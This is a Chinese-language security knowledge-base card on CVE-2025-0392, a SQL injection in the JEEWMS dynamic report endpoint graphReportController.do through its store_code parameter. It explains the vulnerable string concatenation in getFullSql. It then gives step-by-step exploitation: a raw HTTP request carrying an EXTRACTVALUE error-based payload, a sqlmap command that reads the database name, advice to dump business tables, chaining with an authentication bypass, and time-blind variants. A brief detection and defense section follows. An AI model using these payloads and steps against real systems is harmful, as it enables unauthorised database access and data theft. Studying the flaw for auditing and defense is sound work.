---
id: web-generic-sqli-jeewms-graphreport-datagridgraph-store-code
title: JEEWMS 动态报表 graphReportController.do datagridGraph 的 store_code 参数 SQL 注入（CVE-2025-0392）：查询项值直接拼进 WHERE，sqlmap 报错注入读出库名
type: scenario
domain: web
path: web/generic/sqli
technique: jeewms-graphreport-dynamic-query-param-concat-sqli
tags:
- java
- jeecg
- jeewms
- sqli
- error-based
- dynamic-report
- parameter-concat
cve:
- CVE-2025-0392
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1041
  verified_at: '2026-12-10T12:49:22+08:00'
  notes: 已对照原文与15图核对；datagridGraph 按 configId 加载报表 ITEMS→loadQueryParams 取 store_code 用户值包装 LIKE→handleElInSQL/getFullSql 键值直拼 WHERE→JdbcDao.findForJdbc 执行，全程无过滤；sqlmap 判定 error-based 且 current database wms 均与图1-9一致；CVE-2025-0392 与原文标题一致，原文无受影响版本声明故未设 versions
url: /docs/web/generic/sqli/web-generic-sqli-jeewms-graphreport-datagridgraph-store-code/
draft: false
kb_aliases:
- graphReportController.do datagridGraph
- CVE-2025-0392
- store_code SQL 注入
- CgReportQueryParamUtil loadQueryParams
- getFullSql 拼接
- JEEWMS SQL注入
---

## 一句话结论

JEEWMS（JEECG 系）动态报表接口 `graphReportController.do?datagridGraph&configId=<配置>&store_code=<值>` 中，查询项配置里的字段名 `store_code` 被当作请求参数名取出用户值，经 `CgReportQueryParamUtil.loadQueryParams()` 包成 `LIKE '%值%'` 放入参数表，`GraphReportServiceImpl.getFullSql()` 再把 `key + value` 直接字符串拼接进 `WHERE 1=1 AND ...`，最终由 `JdbcDao.findForJdbc()` 交给 JdbcTemplate 执行，全程无过滤/转义，构成 MySQL 注入；用 `store_code=1' AND EXTRACTVALUE(...)-- -` 或 sqlmap `-p store_code` 即可报错回显并读出当前库 `wms`。

## 原理

- **动态报表把"字段配置"变成了参数入口**：`datagridGraph(configId, ...)` 先按 configId 取报表配置，拿到静态 SQL（`CGR_SQL`）与 `ITEMS`（字段/查询项配置）；遍历 `ITEMS` 中对 `ITEM_ISQUERY=Y` 的项调用 `CgReportQueryParamUtil.loadQueryParams(request, item, queryparams)`。查询项里的 `ITEM_FILEDNAME`（如 `store_code`）既是请求参数名，也是最终 SQL 的列名。
- **取值的"安全处理"只做了模糊查询包装**：`loadQueryParams` 里 `value = request.getParameter(filedName)`；若 `value` 含 `*` 则替换为 `%` 并 `params.put(filedName, OP_LIKE + value)`；否则在 `sysfuzsearch=on` 时 `params.put(filedName, OP_LIKE + "'%" + value + "%'")`，否则 `OP_EQ + value`。无论哪个分支，用户值都是拼进一个字符串常量，没有 `PreparedStatement` 占位符、没有转义；中间出现的 `sql_inj_throw(value)` 并未阻断注入。
- **拼 SQL 发生在 service 层**：`queryByCgReportSql()` 先 `handleElInSQL(sql, params)` 处理 `{}` 表达式，再 `getFullSql(sql, params)`：`SELECT t.* FROM (<原SQL>) t WHERE 1=1` 之后循环参数表 `sqlB.append(" AND "); sqlB.append(" " + key + value);`——`key` 是列名、`value` 是带引号的用户数据，直接串接。
- **执行层不二次防护**：`jdbcDao.findForJdbc(querySql)` 调到 `JdbcDao.findForJdbc(String sql, Object... objs)` 的 `jdbcTemplate.queryForList(sql, objs)`，但注入内容已经存在于 `sql` 字符串里，`objs` 参数化对这段拼接无效。
- **为什么能报错回显**：`getFullSql` 的上下文是 `WHERE 1=1 AND store_code LIKE '<用户值>'`，用户传 `1'` 可提前闭合字符串，再拼接 `AND EXTRACTVALUE(...)` 等报错函数；MySQL 5.1+ 的 `EXTRACTVALUE`/`UPDATEXML` 报错会把子查询结果带进错误消息（原文 sqlmap 自动判定 Type: error-based）。
- **边界**：需要有有效的动态报表 `configId` 且其 `ITEMS` 中包含 `isQuery=Y` 的查询项（原文靶场为 `CWSYL`/`store_code`）；数据库为 MySQL 且报错函数可用（不可用时改布尔/时间盲注）；若拦截器要求登录，可结合同产品 AuthInterceptor 白名单缺陷绕过（见关联卡）。

## 触发条件

- 目标暴露 JEEWMS 的 `/jeewms/graphReportController.do`，`datagridGraph` 方法可访问。
- 存在有效 `configId`，且该报表配置的查询项启用了某个可直接由请求参数赋值的字段（原文 `store_code`）。
- 数据库为 MySQL（报错注入依赖 `EXTRACTVALUE/UPDATEXML`），或允许时间/布尔盲注。
- 若 `AuthInterceptor` 生效，需绕过（同产品白名单 contains/`../` 绕过）或以低权限账号登录。

## 利用步骤

1. 找有效 configId：从报表页面、前端 JS、默认配置或历史报表链接收集；访问 `graphReportController.do?datagridGraph&configId=<id>` 看是否返回报表数据。
2. 确认可注入参数：逐个尝试该报表查询项对应的参数（原文 `store_code`），传正常值确认进入 `LIKE '%值%'`。
3. 手工报错注入：`store_code=1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database()),0x7e))-- -`，观察错误消息回显库名。
4. sqlmap 自动化：`python sqlmap.py -u "http://host/jeewms/graphReportController.do?datagridGraph&configId=CWSYL&store_code=1" -p store_code --current-db`，原文判定 error-based、当前库 `wms`。
5. 继续 `--dbs/-D wms --tables/--dump` 取业务数据；注意低频避免影响报表服务。

## PoC

```http
GET /jeewms/graphReportController.do?datagridGraph&configId=CWSYL&store_code=1%27%20AND%20EXTRACTVALUE(5935,CONCAT(0x5c,0x71717e71,(SELECT%20(ELT(5935=5935,1))),0x71716a7071))--%20- HTTP/1.1
Host: target:8083
```

```bash
# sqlmap（原文执行结果：Type: error-based / back-end DBMS: MySQL >= 5.1 / current database: 'wms'）
python sqlmap.py -u "http://localhost:8083/jeewms/graphReportController.do?datagridGraph&configId=CWSYL&store_code=1" -p store_code --current-db
```

```java
// 关键代码形态
String value = request.getParameter(filedName);            // filedName = store_code
params.put(filedName, CgReportConstant.OP_LIKE + "'%" + value + "%'");
// GraphReportServiceImpl.getFullSql()
sqlB.append("SELECT t.* FROM ( ").append(sql).append(" ) t");
sqlB.append("WHERE 1=1 ");
while (it.hasNext()) { sqlB.append(" AND "); sqlB.append(" " + key + value); }
// JdbcDao.findForJdbc(querySql) → jdbcTemplate.queryForList(sql, objs)
```

说明：原文为授权审计演示，configId/参数名/库名以目标实际报表配置为准；未在本地复跑。

## 变体与关联

- 变体：同一报表配置里其它 `isQuery=Y` 的查询项同样是拼接点；`*` 模糊分支（替换为 `%`）与 `OP_EQ` 分支也都会把值串进 SQL，只需按分支调整闭合方式。
- 变体：MySQL 8 或报错函数被拦时改用布尔/时间盲注（`IF(...,SLEEP(4),1)`）。
- 关联：[[web-generic-auth-jeewms-authinterceptor-whitelist-regex-contains-bypass]]（同产品 AuthInterceptor 白名单 contains/`../` 绕过，若报表接口需要登录可先绕过）、[[web-generic-sqli-time-blind-if-sleep-intruder]]、[[web-generic-sqli-blind-filter-bypass-functions]]。
- 审计要点：JEECG 系"在线报表/动态报表"把配置项的列名当请求参数名，这是框架级通用注入面，遇到 `CgReportQueryParamUtil`/`getFullSql` 可直接定位。

## 检测与防御

- 检测：`store_code` 等报表参数出现单引号、`EXTRACTVALUE/UPDATEXML/CONCAT/SLEEP`；MySQL 错误日志/响应中的 XPATH 语法错误；报表接口短时间高频异常请求。
- 防御：动态报表参数全部走 `PreparedStatement` 占位符，列名/排序字段用白名单枚举映射；`getFullSql` 禁止拼接用户值，改由 DAO 参数绑定；限制报表接口访问权限与 configId 枚举面；WAF 拦截报错/时间盲注特征并监控数据库错误。
